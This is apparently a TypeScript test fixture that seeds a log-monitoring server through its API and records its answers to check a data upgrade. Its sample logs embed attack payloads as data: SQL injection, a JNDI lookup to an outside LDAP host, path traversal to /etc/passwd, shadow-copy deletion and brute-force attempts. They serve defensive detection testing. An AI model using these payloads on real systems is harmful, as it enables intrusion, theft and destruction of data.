/**
 * What `npm run upgrade:data` does in a version that is published, through its API: everything
 * that somebody can do in it, once, and then the questions whose answers have to be the same
 * after an upgrade. What is invented here is all that there is in the database.
 */
import { setTimeout as sleep } from 'node:timers/promises';
import { FILE_SOURCES, generate, type GeneratedLine } from '@centinela/loggen';
import { DEV_ADMIN_PASSWORD } from '../packages/server/src/config.js';
import { softPasskey } from '../packages/server/test/helpers/passkey.js';
import { isAtLeast, type Answers, type Delivery } from '../packages/server/test/upgrade/data.js';

const DAY_MS = 86_400_000;
const SEED = 7;
/** With more lines than all the others together, and nothing that those do not have. */
const LONG_SCENARIOS = ['ssh-bruteforce', 'web-recon', 'windows-bruteforce'];
/**
 * An attack that the upgrade finds in the middle: somebody tries one password with many users,
 * five lines each. The rule needs ten of them, and there are six before and six after.
 */
const CUT_SCENARIO = 'password-spray';
const CUT_RULE = '51acc743-fd6b-4807-b520-903760961efb';
const CUT_LINES = 30;
/** Lines of each file that belong to no attack. */
const BACKGROUND_LINES = 6;
/**
 * One day is of longer ago than events are kept (`RETENTION`), with this many visits to the shop.
 * What is more than 35 days old when it arrives has no table of its own, and leaves in another way.
 */
const OLD_DAYS = 30;
const OLD_VISITS = 12;

export type Json = Record<string, unknown>;

/** A server of the version, and who asks it things: the administrator, or a token. */
export class Api {
  private cookies: string[] = [];
  constructor(private readonly base: string) {}

  async signIn(username: string, password: string): Promise<void> {
    const answer = await this.send('POST', '/auth/login', { username, password });
    this.cookies = answer.headers.getSetCookie().map((one) => one.split(';')[0] ?? '');
  }

  async get(path: string): Promise<Json> {
    return (await (await this.send('GET', path)).json()) as Json;
  }

  async itemsOf(path: string): Promise<Json[]> {
    return (await this.get(path)).items as Json[];
  }

  async ask(method: 'POST' | 'PATCH' | 'PUT', path: string, body?: unknown): Promise<Json> {
    const answer = await this.send(method, path, body);
    return answer.status === 204 ? {} : ((await answer.json()) as Json);
  }

  async deliver(token: string, { source, host, lines }: Delivery): Promise<void> {
    const answer = await fetch(`${this.base}/ingest?source=${source}&host=${host}`, {
      method: 'POST',
      headers: { authorization: `Bearer ${token}`, 'content-type': 'text/plain' },
      body: lines.join('\n'),
    });
    if (!answer.ok) throw new Error(`${source} of ${host}: ${await answer.text()}`);
  }

  private async send(method: string, path: string, body?: unknown): Promise<Response> {
    const csrf = this.cookies.find((one) => one.includes('csrf'))?.split('=')[1] ?? '';
    const text = typeof body === 'string';
    const answer = await fetch(`${this.base}${path}`, {
      method,
      headers: {
        cookie: this.cookies.join('; '),
        'x-csrf-token': decodeURIComponent(csrf),
        ...(body === undefined ? {} : { 'content-type': text ? 'text/plain' : 'application/json' }),
      },
      ...(body === undefined ? {} : { body: text ? body : JSON.stringify(body) }),
    });
    if (!answer.ok) throw new Error(`${method} ${path}: ${await answer.text()}`);
    return answer;
  }
}

const iso = (ms: number) => new Date(ms).toISOString();
const idOf = (value: unknown) => String((value as Json).id);

/** Lines of the generator from a day on, the oldest first. */
function linesFrom(startMs: number, wanted: (line: GeneratedLine) => boolean): GeneratedLine[] {
  const { lines } = generate({ seed: SEED, days: 3, startMs, small: true });
  return lines.filter(wanted).sort((a, b) => a.tsUs - b.tsUs);
}

/** What each machine sends at once: what an attack leaves in one of its files. */
function deliveries(lines: GeneratedLine[]): Delivery[] {
  const all = new Map<string, Delivery>();
  for (const { scenario, host, file, text } of lines) {
    const key = `${scenario ?? ''} ${host} ${file}`;
    const delivery = all.get(key) ?? { host, source: FILE_SOURCES[file], lines: [] };
    delivery.lines.push(text);
    all.set(key, delivery);
  }
  return [...all.values()];
}

/** Two machines that the generator does not have, with what 0.2 began to read. */
const otherMachines = (day: string): Delivery[] => [
  {
    host: 'fw-01',
    source: 'fortigate',
    lines: [
      `date=${day} time=20:00:01 devname="fw-01" devid="FGT60F0000000001" tz="+0000" logid="0000000013" type="traffic" subtype="forward" level="notice" vd="root" srcip=10.20.0.31 srcport=51544 srcintf="internal" dstip=198.51.100.23 dstport=4444 dstintf="wan1" sessionid=88101 proto=6 action="deny" policyid=0 service="tcp/4444"`,
    ],
  },
  {
    host: 'printer-02',
    source: 'syslog',
    lines: [`<11>1 ${day}T20:05:00Z printer-02 spooler 77 - - paper jam in tray 2`],
  },
];

/** What 0.4.1 began to read, and lines that nobody can, which it began to keep. */
const newerMachines = (day: string): Delivery[] => [
  {
    host: 'rb-01',
    source: 'mikrotik',
    lines: [
      `<131>${day}T20:10:00Z rb-01 system,error,critical login failure for user admin from 203.0.113.90 via winbox`,
      `<134>${day}T20:11:00Z rb-01 system,info dns changed by winbox:admin@10.20.0.15 (/ip dns set servers=198.51.100.53)`,
    ],
  },
  {
    host: 'web-01',
    source: 'nginx_access',
    lines: ['Traceback (most recent call last):', '  File "/srv/shop/pay.py", line 12, ñ, 漢'],
  },
];

/**
 * What 0.4.2 began to read: the log of a Caddy, and a text of more than 8,192 characters to its
 * end, in what somebody asks for and in what somebody runs.
 */
const longerTexts = (day: string): Delivery[] => [
  {
    host: 'proxy-01',
    source: 'caddy_access',
    lines: [
      JSON.stringify({
        level: 'info',
        ts: Date.parse(`${day}T20:20:00Z`) / 1000,
        logger: 'http.log.access.log0',
        msg: 'handled request',
        request: {
          remote_ip: '203.0.113.120',
          remote_port: '53750',
          client_ip: '203.0.113.120',
          proto: 'HTTP/2.0',
          method: 'GET',
          host: 'shop.example.org',
          uri: `/search?q=${'a'.repeat(9_000)}'+UNION+SELECT+card+FROM+orders--`,
          headers: { 'User-Agent': ['Mozilla/5.0'] },
        },
        bytes_read: 0,
        user_id: '',
        duration: 0.002,
        size: 142,
        status: 200,
      }),
    ],
  },
  {
    host: 'ws-0187',
    source: 'windows_event',
    lines: [
      JSON.stringify({
        ProviderName: 'Microsoft-Windows-Security-Auditing',
        EventID: 4688,
        TimeCreated: `${day} 20:25:00 +0000`,
        EventRecordID: 98213,
        Channel: 'Security',
        Computer: 'ws-0187',
        EventData: {
          SubjectUserName: 'ana.quispe',
          SubjectDomainName: 'ACME',
          NewProcessName: 'C:\\Windows\\System32\\vssadmin.exe',
          CommandLine: `vssadmin.exe ${' '.repeat(9_000)}delete shadows /all /quiet`,
          ParentProcessName: 'C:\\Windows\\System32\\cmd.exe',
        },
      }),
    ],
  },
];

/**
 * What 0.4.3 began to see: a request with a method that nobody uses, a header behind a long
 * address, a password that failed by keyboard-interactive, and two events that Windows writes
 * with spaces at the end of a name and without names.
 */
const writtenAnotherWay = (day: string): Delivery[] => [
  {
    host: 'web-01',
    source: 'nginx_access',
    lines: [
      `203.0.113.121 - - [${new Date(day).toUTCString().slice(5, 16).replaceAll(' ', '/')}:20:30:00 +0000] "GE.T /download?file=../../../../etc/passwd HTTP/1.1" 200 1843 "-" "curl/8.5.0"`,
    ],
  },
  {
    host: 'proxy-01',
    source: 'caddy_access',
    lines: [
      JSON.stringify({
        level: 'info',
        ts: Date.parse(`${day}T20:35:00Z`) / 1000,
        logger: 'http.log.access.log0',
        msg: 'handled request',
        request: {
          remote_ip: '203.0.113.122',
          remote_port: '53751',
          client_ip: '203.0.113.122',
          proto: 'HTTP/2.0',
          method: 'GET',
          host: 'shop.example.org',
          uri: `/search?q=${'a'.repeat(9_000)}`,
          headers: {
            'User-Agent': ['Mozilla/5.0'],
            'X-Shop': ['$' + '{jndi:ldap://198.51.100.80/a}'],
          },
        },
        bytes_read: 0,
        user_id: '',
        duration: 0.002,
        size: 142,
        status: 200,
      }),
    ],
  },
  {
    host: 'bastion-01',
    source: 'linux_auth',
    lines: [
      `${day}T20:40:00.000000+00:00 bastion-01 sshd[4120]: error: PAM: Authentication failure for ana from 203.0.113.123`,
    ],
  },
  {
    host: 'ws-0187',
    source: 'windows_event',
    lines: [
      JSON.stringify({
        ProviderName: 'Microsoft-Windows-Security-Auditing',
        EventID: 4624,
        TimeCreated: `${day} 20:45:00 +0000`,
        EventRecordID: 98301,
        Channel: 'Security',
        Computer: 'ws-0187',
        EventData: {
          SubjectUserSid: 'S-1-0-0',
          TargetUserName: 'ana.quispe',
          TargetDomainName: 'ACME',
          LogonType: 3,
          LogonProcessName: 'NtLmSsp ',
          AuthenticationPackageName: 'NTLM',
          KeyLength: 0,
          IpAddress: '10.20.0.77',
        },
      }),
      JSON.stringify({
        ProviderName: 'MsiInstaller',
        EventID: 1040,
        TimeCreated: `${day} 20:46:00 +0000`,
        EventRecordID: 5120,
        Channel: 'Application',
        Computer: 'ws-0187',
        StringInserts: ['\\\\10.20.0.77\\public\\tool.msi', '4120', '(NULL)'],
      }),
    ],
  },
];

/**
 * What 0.4.4 began to read: what the OpenSSH of a Windows says of who tries to come in, in a log
 * of its own.
 */
const sshOfWindows = (day: string): Delivery[] => [
  {
    host: 'ws-0142',
    source: 'windows_event',
    lines: ['admin', 'backup'].map((name, n) =>
      JSON.stringify({
        ProviderName: 'OpenSSH',
        EventID: 4,
        Version: 0,
        Level: 4,
        TimeCreated: `${day} 21:10:0${n}.1234567 +0000`,
        Channel: 'OpenSSH/Operational',
        Computer: 'ws-0142.corp.example',
        EventData: {
          process: 'sshd-session.exe',
          payload: `Failed password for ${name} from 203.0.113.132 port ${40_100 + n} ssh2`,
        },
      }),
    ),
  },
];

/** A log of before that somebody brings by hand (0.4.4): nobody is told of what it raises. */
const broughtByHand = (day: string): Delivery => ({
  host: 'bastion-01',
  source: 'linux_auth',
  lines: Array.from(
    { length: 12 },
    (_, n) =>
      `${day}T21:00:${String(n).padStart(2, '0')}.000000+00:00 bastion-01 sshd[${4200 + n}]: Failed password for root from 203.0.113.131 port ${40_000 + n} ssh2`,
  ),
});

const OWN_RULE = '6f1a2c3d-5b7e-4f80-9a1b-2c3d4e5f6071';
/** A rule as somebody writes one in the dashboard. */
const ownRule = (level: string) => `title: Somebody used sudo in the temporary folder
id: ${OWN_RULE}
status: test
description: A rule of this installation.
author: Ana
date: 2026-12-01
logsource:
    product: linux
    service: sudo
detection:
    selection:
        PWD|startswith: '/tmp'
    condition: selection
level: ${level}
`;

/**
 * An event that was told already is written with its id alone. None is written with what the
 * rules of the version look at it for, which is of the rules and not of the event.
 */
function once(value: unknown, told: Set<unknown>): unknown {
  if (Array.isArray(value)) return value.map((one) => once(one, told));
  if (value === null || typeof value !== 'object') return value;
  if ('fields' in value && 'message' in value && 'id' in value) {
    const { logsources: _logsources, ...event } = value as Json;
    if (told.has(value.id)) return { id: value.id };
    told.add(value.id);
    return event;
  }
  return Object.fromEntries(Object.entries(value).map(([key, one]) => [key, once(one, told)]));
}

/** A list without what changes by itself in its items after it is asked for. */
const without =
  (...keys: string[]) =>
  ({ items, ...rest }: Json): Json => ({
    ...rest,
    items: (items as Json[]).map((item) =>
      Object.fromEntries(Object.entries(item).filter(([key]) => !keys.includes(key))),
    ),
  });

/** Fills a version and asks it. */
export async function fill(api: Api, version: string): Promise<Omit<Answers, 'settings'>> {
  const since = (first: string) => isAtLeast(version, first);
  const today = Math.floor(Date.now() / DAY_MS) * DAY_MS;
  const old = today - OLD_DAYS * DAY_MS;
  const recent = `from=${iso(today - 6 * DAY_MS)}&to=${iso(today)}`;
  const everyAlert = `/alerts?from=${iso(old)}&to=${iso(today)}&limit=200`;
  const eventsOf = (day: number) =>
    `/events?from=${iso(day)}&to=${iso(day + DAY_MS - 1)}&limit=200`;

  // ---- what there is before anything arrives ---------------------------------------------

  const token = String((await api.ask('POST', '/tokens', { label: 'collector' })).secret);
  const revoked = await api.ask('POST', '/tokens', {
    label: 'the one of before',
    ...(since('0.2.0') ? { sources: ['linux_auth'], hosts: ['bastion-*'] } : {}),
  });
  await api.ask('POST', `/tokens/${idOf(revoked.token)}/revoke`);
  if (since('0.3.0')) {
    const list = await api.ask('POST', '/indicators/lists', {
      name: 'Addresses of the last campaign',
      origin: 'https://lists.example.org',
    });
    const file = `/indicators/lists/${idOf(list)}/file?apply=true`;
    await api.ask('POST', file, '203.0.113.45\n203.0.113.99\n');
  }
  if (since('0.4.1')) {
    const timezone = 'America/Lima';
    const firewall = { name: 'fw-01', address: '10.20.0.1', kind: 'fortigate', timezone };
    await api.ask('POST', '/devices', firewall);
    const router = { name: 'rb-01', address: '10.20.0.2', kind: 'mikrotik', timezone };
    await api.ask('POST', '/devices', router);
  }
  if (since('0.4.2')) {
    // One of the two logs never comes.
    await api.ask('POST', '/hosts', {
      name: 'proxy-01',
      system: 'linux',
      sources: ['caddy_access', 'traefik_access'],
      serverUrl: 'https://ambar.example.org',
    });
  }

  // ---- what the machines send ------------------------------------------------------------

  const known = (line: GeneratedLine) =>
    since('0.2.0') || ['auth', 'access', 'sysmon'].includes(line.file);
  const seen = new Map<string, number>();
  const oneOfTheFirst = (line: GeneratedLine) => {
    const file = `${line.host} ${line.file}`;
    seen.set(file, (seen.get(file) ?? 0) + 1);
    return (seen.get(file) ?? 0) <= BACKGROUND_LINES;
  };
  const skipped = new Set([...LONG_SCENARIOS, CUT_SCENARIO]);
  const cut = linesFrom(today - 3 * DAY_MS, (line) => line.scenario === CUT_SCENARIO);
  // An attack, and visits that no alert keeps, so that they leave with their day.
  let visits = 0;
  const oldDay = linesFrom(
    old - DAY_MS,
    ({ scenario, host, file, tsUs }) =>
      Math.floor(tsUs / 1000 / DAY_MS) * DAY_MS === old &&
      host === 'web-01' &&
      file === 'access' &&
      (scenario === 'sqli' || (scenario === null && visits++ < OLD_VISITS)),
  );
  for (const delivery of [
    ...deliveries(oldDay),
    ...deliveries(
      linesFrom(
        today - 5 * DAY_MS,
        (line) =>
          known(line) &&
          (line.scenario === null ? oneOfTheFirst(line) : !skipped.has(line.scenario)),
      ),
    ),
    ...(since('0.2.0') ? otherMachines(iso(today - 3 * DAY_MS).slice(0, 10)) : []),
    ...(since('0.4.1') ? newerMachines(iso(today - 3 * DAY_MS).slice(0, 10)) : []),
    ...(since('0.4.2') ? longerTexts(iso(today - 3 * DAY_MS).slice(0, 10)) : []),
    ...(since('0.4.3') ? writtenAnotherWay(iso(today - 3 * DAY_MS).slice(0, 10)) : []),
    ...(since('0.4.4') ? sshOfWindows(iso(today - 3 * DAY_MS).slice(0, 10)) : []),
    ...deliveries(cut.slice(0, CUT_LINES)),
  ]) {
    await api.deliver(token, delivery);
  }
  if (since('0.4.4')) {
    // The same file twice: its lines are there once.
    const { source, host, lines } = broughtByHand(iso(today - 4 * DAY_MS).slice(0, 10));
    const upload = `/ingest/upload?source=${source}&host=${host}`;
    await api.ask('POST', upload, lines.join('\n'));
    await api.ask('POST', upload, lines.join('\n'));
  }

  // ---- what people do --------------------------------------------------------------------

  const alerts = await api.itemsOf(everyAlert);
  const [first, second, third, ...others] = alerts.map(idOf);
  await api.ask('PATCH', `/alerts/${first}`, { status: 'acknowledged', note: 'Mine: ñ, 漢' });
  await api.ask('PATCH', `/alerts/${second}`, {
    status: 'closed',
    resolution: 'true_positive',
    note: 'The account is blocked.',
  });
  await api.ask('PATCH', `/alerts/${third}`, { status: 'closed', resolution: 'false_positive' });
  await api.ask('POST', '/alerts/bulk', {
    ids: others.slice(0, 2),
    status: 'closed',
    resolution: 'benign',
  });
  const ruleOff = String(alerts.at(-1)?.ruleId);
  await api.ask('PATCH', `/rules/${ruleOff}`, { enabled: false });
  const otherRule = String(alerts.at(-2)?.ruleId);

  if (since('0.2.0')) {
    await api.ask('POST', '/hosts', {
      name: 'files-01',
      system: 'linux',
      sources: ['linux_auth'],
      serverUrl: 'https://ambar.example.org',
    });
    await api.ask('PATCH', '/hosts/bastion-01', { silentAfterSeconds: 7200, note: 'The way in' });
    await api.ask('POST', '/connectors', {
      kind: 'm365',
      name: 'm365-office',
      settings: {
        tenantId: '5a1f0c9e-2b7d-4a63-8c0e-1d2f3a4b5c6d',
        clientId: '6b2f1dae-3c8e-4b74-9d1f-2e3f4b5c6d7e',
        contentTypes: ['Audit.AzureActiveDirectory'],
        domains: ['example.org'],
      },
      credentials: { clientSecret: 'an-invented-secret' },
    });
  }

  if (since('0.3.0')) {
    await api.ask('PATCH', `/rules/${otherRule}`, { level: 'low' });
    const conditions = [{ field: 'source.ip', kind: 'is', values: ['198.51.100.7'] }];
    const reason = 'The scanner of the office';
    const ended = await api.ask('POST', '/exceptions', {
      ruleId: null,
      conditions,
      reason,
      days: 30,
    });
    await api.ask('POST', `/exceptions/${idOf(ended.exception)}/end`);
    await api.ask('POST', '/exceptions', { ruleId: otherRule, conditions, reason, days: 90 });
    await api.ask('POST', '/searches', { name: 'Failed as root', q: 'root and outcome:failure' });
    await api.ask('POST', '/inventory', {
      text: 'host,importance,owner,note\nweb-01,critical,Sales,The shop\ndb-01,high,,\n',
      apply: true,
    });
    const [person] = await api.itemsOf('/entities?kind=user');
    await api.ask('PATCH', `/entities/user/${encodeURIComponent(String(person?.name))}`, {
      importance: 'high',
      note: 'Has the keys',
    });
    await api.ask('POST', '/rules', { source: ownRule('low') });
    await api.ask('PUT', `/rules/${OWN_RULE}`, { source: ownRule('medium'), version: 1 });
    await api.ask('POST', `/rules/${OWN_RULE}/hunt`, {
      from: iso(today - 5 * DAY_MS),
      to: iso(today),
    });
    await sleep(3000);
  }

  if (since('0.4.0')) {
    await api.ask('POST', '/accounts', { username: 'luis', name: 'Luis', role: 'analyst' });
    const webhook = { credentials: { url: 'https://hooks.example.org/ambar' } };
    await api.ask('POST', '/destinations', {
      kind: 'webhook',
      name: 'Tickets',
      language: 'es',
      rules: { level: 'high', hours: null, cases: true, summaryAt: null, timeZone: 'America/Lima' },
      dashboardUrl: 'https://ambar.example.org',
      settings: {},
      ...webhook,
    });
    const isolate = await api.ask('POST', '/actions', {
      name: 'Isolate a host',
      description: 'Takes it out of the network.',
      target: 'host',
      approvers: 'other',
      ...webhook,
    });
    const opened = await api.ask('POST', '/cases', {
      title: 'The shop was looked at',
      alertIds: others.slice(3, 6),
    });
    await api.ask('POST', `/cases/${idOf(opened.case)}/comments`, { text: 'I asked who did it.' });
    await api.ask('POST', `/cases/${idOf(opened.case)}/tasks`, { text: 'Look at the other shop' });
    // It is refused, so that nothing is sent and nothing ends by itself.
    const runs = `/cases/${idOf(opened.case)}/runs`;
    const { runs: waiting } = await api.ask('POST', runs, {
      actionId: idOf(isolate.action),
      target: 'web-01',
      reason: 'It may be taken.',
    });
    const [run] = waiting as Json[];
    await api.ask('POST', `${runs}/${idOf(run)}/reject`, { note: 'It is the shop.' });
    const closed = await api.ask('POST', '/cases', { title: 'A test', alertIds: [others[6]] });
    await api.ask('POST', `/cases/${idOf(closed.case)}/close`, {
      resolution: 'benign',
      summary: 'It was us.',
    });
    const twice = await api.ask('POST', '/cases', { title: 'Opened twice' });
    await api.ask('POST', `/cases/${idOf(twice.case)}/close`, {
      resolution: 'mistake',
      summary: 'The other one has it.',
    });
    // What somebody thinks of it before it is closed.
    await api.ask('PATCH', `/alerts/${others[7]}`, {
      status: 'acknowledged',
      resolution: 'true_positive',
    });
    const password = DEV_ADMIN_PASSWORD;
    await api.ask('POST', '/auth/keys', { password, name: 'Tickets', role: 'viewer', days: 365 });
    const { challenge } = await api.ask('POST', '/auth/passkeys/draft', { password });
    const passkey = softPasskey({ origin: 'https://ambar.example.org' });
    await api.ask('POST', '/auth/passkeys', passkey.create(String(challenge)));
  }

  if (since('0.4.2')) await api.ask('POST', '/hosts/printer-02/retire');

  if (since('0.4.1')) {
    // What nobody could read is written down a moment after it arrives.
    while ((await api.itemsOf('/hosts/web-01/unread')).length === 0) await sleep(200);
  }

  // ---- what it says of all that ----------------------------------------------------------

  const at = iso(Date.now());
  const questions: Answers['questions'] = [];
  const told = new Set<unknown>();
  const asked = async (get: string, part: (said: Json) => unknown = (said) => said) => {
    questions.push({ get, said: once(part(await api.get(get)), told) });
  };

  for (let day = today - 6 * DAY_MS; day < today; day += DAY_MS) await asked(eventsOf(day));
  await asked(everyAlert);
  // Its rule, and why it fired, are said with the rules of each version.
  for (const id of alerts.map(idOf)) {
    await asked(`/alerts/${id}`, ({ rule: _rule, why: _why, ...said }) => said);
  }
  await asked(`/stats/overview?${recent}&bucket=1d`);
  await asked(`/rules/${ruleOff}`, ({ rule }) => ({ rule: { enabled: (rule as Json).enabled } }));
  if (since('0.2.0')) {
    // Some of them leave with the oldest day.
    await asked('/hosts', without('eventsLast24h'));
    // They go on trying, and nobody answers one that is invented.
    const tries = ['status', 'lastRunAt', 'nextRunAt', 'failures', 'lastError', 'updatedAt'];
    await asked('/connectors', without(...tries));
  }
  if (since('0.3.0')) {
    await asked(`/rules/${otherRule}`, ({ rule }) => ({ rule: { level: (rule as Json).level } }));
    for (const what of ['', '/versions', '/hunt']) await asked(`/rules/${OWN_RULE}${what}`);
    for (const path of ['/exceptions', '/searches', '/indicators/lists']) await asked(path);
    for (const kind of ['host', 'user', 'address']) await asked(`/entities?kind=${kind}`);
    await asked(`/events?${recent}&limit=200&q=${encodeURIComponent('root and outcome:failure')}`);
  }
  if (since('0.4.0')) {
    await asked('/accounts', without('lastSignInAt'));
    await asked('/destinations', without('failingSince', 'error', 'nextAttemptAt', 'lastSentAt'));
    for (const path of ['/actions', '/cases', '/auth/keys', '/auth/passkeys']) await asked(path);
    for (const { id } of await api.itemsOf('/cases')) await asked(`/cases/${String(id)}`);
  }
  if (since('0.4.1')) {
    // Whether there is a collector is of each installation.
    await asked('/devices', ({ items }) => ({ items }));
    await asked('/hosts/web-01/unread');
  }
  const get = eventsOf(old);
  return {
    token,
    at,
    later: deliveries(cut.slice(CUT_LINES, 2 * CUT_LINES)),
    laterRule: CUT_RULE,
    ...(since('0.3.0')
      ? { left: { day: iso(old).slice(0, 10), get, said: once(await api.get(get), new Set()) } }
      : {}),
    questions,
  };
}

/**
 * The oldest day leaves the database, now that somebody said for how long events are kept. The
 * server takes nothing out in the ten minutes after it starts.
 */
export async function oldestDayLeaves(api: Api): Promise<void> {
  while (((await api.get('/archive')).days as Json[]).length === 0) await sleep(10_000);
}
